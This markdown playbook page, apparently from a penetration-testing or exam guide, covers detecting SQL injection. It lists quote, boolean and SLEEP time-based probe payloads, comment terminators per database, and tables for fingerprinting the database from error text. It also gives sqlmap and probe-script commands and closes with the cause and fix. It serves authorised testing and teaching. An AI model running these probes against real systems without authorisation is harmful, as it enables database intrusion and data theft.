# Detecting SQL injection (moves 1 and 2)

Test **every** input: query params, form fields, path segments (`/photo/3`), cookies, headers,
JSON values, GraphQL arguments, search boxes, sort/order params.

## 1. Break it

Send each probe and compare with the normal response.

| Step | Send | If you see… | It means → next |
|---|---|---|---|
| 1 | `'` | DB error / 500 / empty result | string context, injectable → step 2 |
| 2 | `''` | back to normal | confirmed: your quote was closing their string |
| 3 | `"` | error (and `'` didn't) | double-quoted context: use `"` instead of `'` everywhere |
| 4 | numeric field: `2-1` vs `1` | same page | numeric context: no quote needed (`0 UNION…`, `1 AND 1=2`) |
| 5 | `x' AND '1'='1` vs `x' AND '1'='2` | two different pages | boolean oracle exists → [boolean-blind](boolean-blind.md) |
| 6 | `x' AND SLEEP(2)-- -` | 2 s slower | time oracle (MySQL/MariaDB) → [time-blind](time-blind.md) |
| 7 | LIKE search: `%' -- ` | every row | you're inside `LIKE '%…%'` → start payloads with `%'` |

Nothing changes for any probe? Try the other inputs, then the cookie/headers, then
[time-blind](time-blind.md) step 1 (some apps swallow everything).

**Close the rest of the query.** Whatever follows your input in the server's query must be
commented out or it breaks your syntax:

| DBMS | Comment | In a URL |
|---|---|---|
| MySQL/MariaDB | `-- -` (needs the space; the trailing `-` keeps it) or `#` | `--+`, `%23` |
| SQLite, PostgreSQL, MSSQL, Oracle | `--` | `--` |

If you see a syntax error **after** adding your payload, read where it says `near '...'`: that's
the leftover text you forgot to close (a `%'`, a `)`, `OR …`).

## 2. Which DBMS?

**Read the error from step 1** — it usually names the database:

| Error text contains | DBMS |
|---|---|
| `You have an error in your SQL syntax; … MySQL server` | MySQL |
| `… MariaDB server version` | MariaDB (same payloads as MySQL) |
| `sqlite3.OperationalError`, `unrecognized token`, `near "x": syntax error` | SQLite |
| `unterminated quoted string`, `psycopg2`, `PG::` | PostgreSQL |
| `Unclosed quotation mark after the character string` | MSSQL |
| `ORA-01756: quoted string not properly terminated`, `ORA-xxxxx` | Oracle |

**No error shown?** Ask each DBMS a question only it understands (inside a true/false or time
payload). The one that doesn't break the page is the one you're on:

| Condition (put it where `1=1` goes) | True only on |
|---|---|
| `sqlite_version() IS NOT NULL` | SQLite |
| `@@version LIKE '%MariaDB%'` | MariaDB |
| `@@version_comment IS NOT NULL` / `CONNECTION_ID()=CONNECTION_ID()` | MySQL/MariaDB |
| `version() LIKE 'PostgreSQL%'` | PostgreSQL |
| `@@SERVERNAME IS NOT NULL` / `LEN('a')=1` | MSSQL |
| `(SELECT 1 FROM dual)=1` + `LENGTH('a')=1` | Oracle |

Stack hints: Python Flask + stdlib → usually SQLite; PHP → usually MySQL/MariaDB; .NET → MSSQL;
Java enterprise → Oracle/Postgres.

## 3. Pick the technique
→ the table in [README.md](README.md#move-3--what-you-observe-decides-the-technique).

## Fast automated check
```bash
python scripts/sqli/sqli_probe.py "$T/search?q=FUZZ"
python scripts/sqli/sqli_probe.py "$T/login" --data 'username=FUZZ&password=x'
sqlmap -u "$T/search?q=x" --batch --level 3 --risk 2        # tools/sqlmap.md
```
`sqli_probe.py` prints each probe's status/length/time + error, then an `[analysis]` line telling
you which playbook fits.

## Why it happens
Every SQLi has one cause: **user input is concatenated into the SQL text** instead of being passed
as a parameter. The probes above work because a quote or an operator in the input changes the
*structure* of the query. Full explanation, vulnerable/fixed code and the write-up template:
[tools/sqlmap.md step 6](../tools/sqlmap.md#step-6--explain-what-sqlmap-did-write-up--exam).

## Fix
Parameterised queries / prepared statements everywhere; allowlists for identifiers; generic errors;
least-privilege DB user.
